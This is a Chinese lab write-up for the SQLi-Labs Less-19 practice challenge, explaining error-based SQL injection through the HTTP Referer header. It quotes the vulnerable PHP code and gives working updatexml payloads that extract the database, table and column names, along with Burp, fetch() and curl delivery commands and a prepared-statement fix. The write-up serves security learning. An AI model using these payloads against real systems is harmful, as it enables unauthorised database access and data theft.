# SQLi-Labs Less-19 Referer 注入 通关笔记

> L19 和 L18 一模一样，只是换了个请求头：**`Referer`**。

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-19 (Header Injection - Referer field - Error Based) |
| 地址 | `http://localhost/sqli-labs/Less-19/` |
| 注入点 | **`Referer` 请求头** |
| 方法 | 报错注入 |

---

## 二、后台代码

```php
$uagent = $_SERVER['HTTP_REFERER'];    // ← 这里换成了 Referer

if($row){
    $insert = "INSERT INTO `security`.`referers`
               (`referer`, `ip_address`)
               VALUES ('$uagent', '$IP')";
    mysqli_query($con1, $insert);
    echo 'Your Referer is: ' .$uagent;    // 页面上还会显示你的 Referer
    print_r(mysqli_error($con1));
}
```

### 2.1 和 L18 的差别

| | L18 | **L19** |
| --- | --- | --- |
| 请求头 | `User-Agent` | **`Referer`** |
| 表 | `uagents` | **`referers`** |
| 列 | 3 列（uagent, ip, username） | **2 列（referer, ip）** |
| 页面上显示 | 不显示 | **会显示 `Your Referer is: ...`** |

**其他完全一样。**

---

## 三、我的解题步骤

### 步骤 1：登录

**`admin` / `admin`。**

### 步骤 2：改 Referer

**抓包，把 `Referer` 改成：**

```
1' and updatexml(1,concat(0x7e,database()),1) and '1'='1
```

**实测返回：**

```
XPATH syntax error: '~security~'
```

### 步骤 3：爆表名

```
1' and updatexml(1,concat(0x7e,
(select group_concat(table_name) from information_schema.tables
where table_schema=database()),0x7e),1) and '1'='1
```

**实测：**

```
'~emails,referers,uagents,users~'
```

### 步骤 4：爆字段

```
1' and updatexml(1,concat(0x7e,
(select group_concat(column_name) from information_schema.columns
where table_name='users' and table_schema=database()),0x7e),1) and '1'='1
```

**实测：**

```
'~id,username,password~'
```

---

## 四、原理分析

### 4.1 Referer 是什么

**浏览器告诉服务器："我是从哪个页面跳过来的"。**

```
浏览器访问 A 页面 → 点链接到 B 页面
                    └─ 请求 B 时带上 Referer: A 的地址
```

**很多网站会记录它（统计来源、防盗链）。**

### 4.2 为什么也是注入点

```php
$uagent = $_SERVER['HTTP_REFERER'];
$insert = "INSERT INTO referers VALUES ('$uagent', '$IP')";
```

**一样的字符串拼接，一样的没过滤。**

### 4.3 为什么还是 `and '1'='1'` 收尾

**因为注入点在 `VALUES ('$uagent', ...)` 里，需要保持语法完整。**

---

## 五、抓包怎么做

### Burp

**登录 admin/admin → 拦包 → 找 `Referer:` 行 → 改成 payload → Forward。**

### Console

```js
fetch('/sqli-labs/Less-19/',{
  method:'POST',
  headers:{
    'Content-Type':'application/x-www-form-urlencoded',
    'Referer':"1' and updatexml(1,concat(0x7e,database()),1) and '1'='1"
  },
  body:'uname=admin&passwd=admin&submit=Submit'
}).then(r=>r.text()).then(t=>document.body.innerHTML=t)
```

### curl

```bash
curl -s "http://localhost/sqli-labs/Less-19/" \
  -d "uname=admin&passwd=admin&submit=Submit" \
  -H "Referer: 1' and updatexml(1,concat(0x7e,database()),1) and '1'='1"
```

---

## 六、L18 / L19 对比

| | L18 | **L19** |
| --- | --- | --- |
| 头 | User-Agent | **Referer** |
| 表 | uagents | **referers** |
| 页面是否显示 | 否 | **是（`Your Referer is:`）** |
| payload | 一样 | 一样 |

**唯一的区别是"改哪个头"。**

---

## 七、踩坑

### 坑 1：改错头

**这关是 `Referer`，不是 `User-Agent`。**

### 坑 2：没登录

**必须先 `admin`/`admin` 登录成功。**

### 坑 3：忘写 `and '1'='1'`

**会导致语法错误。**

### 坑 4：Referer 里不能有换行

**HTTP 头不能换行，payload 必须写成一行。**

---

## 八、防御

```php
$stmt = $mysqli->prepare("INSERT INTO referers (referer, ip_address) VALUES (?, ?)");
$stmt->bind_param('ss', $referer, $ip);
$stmt->execute();
```

**和 L18 一样：所有请求头都不可信。**

---

## 九、总结

| 要点 | 内容 |
| --- | --- |
| 注入点 | `Referer` 请求头 |
| 表 | `referers`（2 列） |
| 前提 | 登录成功 |
| payload | `1' and updatexml(...) and '1'='1` |

**一句话**：

> **L19 就是 L18 换成了 Referer——HTTP 头有一个算一个，都不能信。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [MDN: Referer](https://developer.mozilla.org/zh-CN/docs/Web/HTTP/Headers/Referer)
